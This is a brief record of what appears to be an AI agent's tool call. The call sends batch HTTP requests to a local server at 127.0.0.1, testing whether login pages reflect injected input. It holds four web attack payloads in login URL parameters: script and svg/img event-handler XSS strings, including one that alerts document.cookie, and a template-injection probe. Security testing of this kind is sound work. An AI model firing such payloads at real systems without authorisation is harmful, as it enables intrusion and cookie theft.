# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 测试XSS payload在POST/GET是否被反射输出","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:5003","concurrent":4,"delay-seconds":0,"https":"auto","max-body-size":2048,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e\n/employee/login?username=\u003cscript\u003ealert(1)\u003c/script\u003e\n/admin/login?username=\"\u003e\u003cimg src=x onerror=alert(document.cookie)\u003e\n/employee/login?message={{7*7}}\n/admin/login?error=\"\u003e\u003csvg onload=alert(1)\u003e\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","redirect-times":0,"timeout":10},"identifier":"xss_payload_test_login"}
```

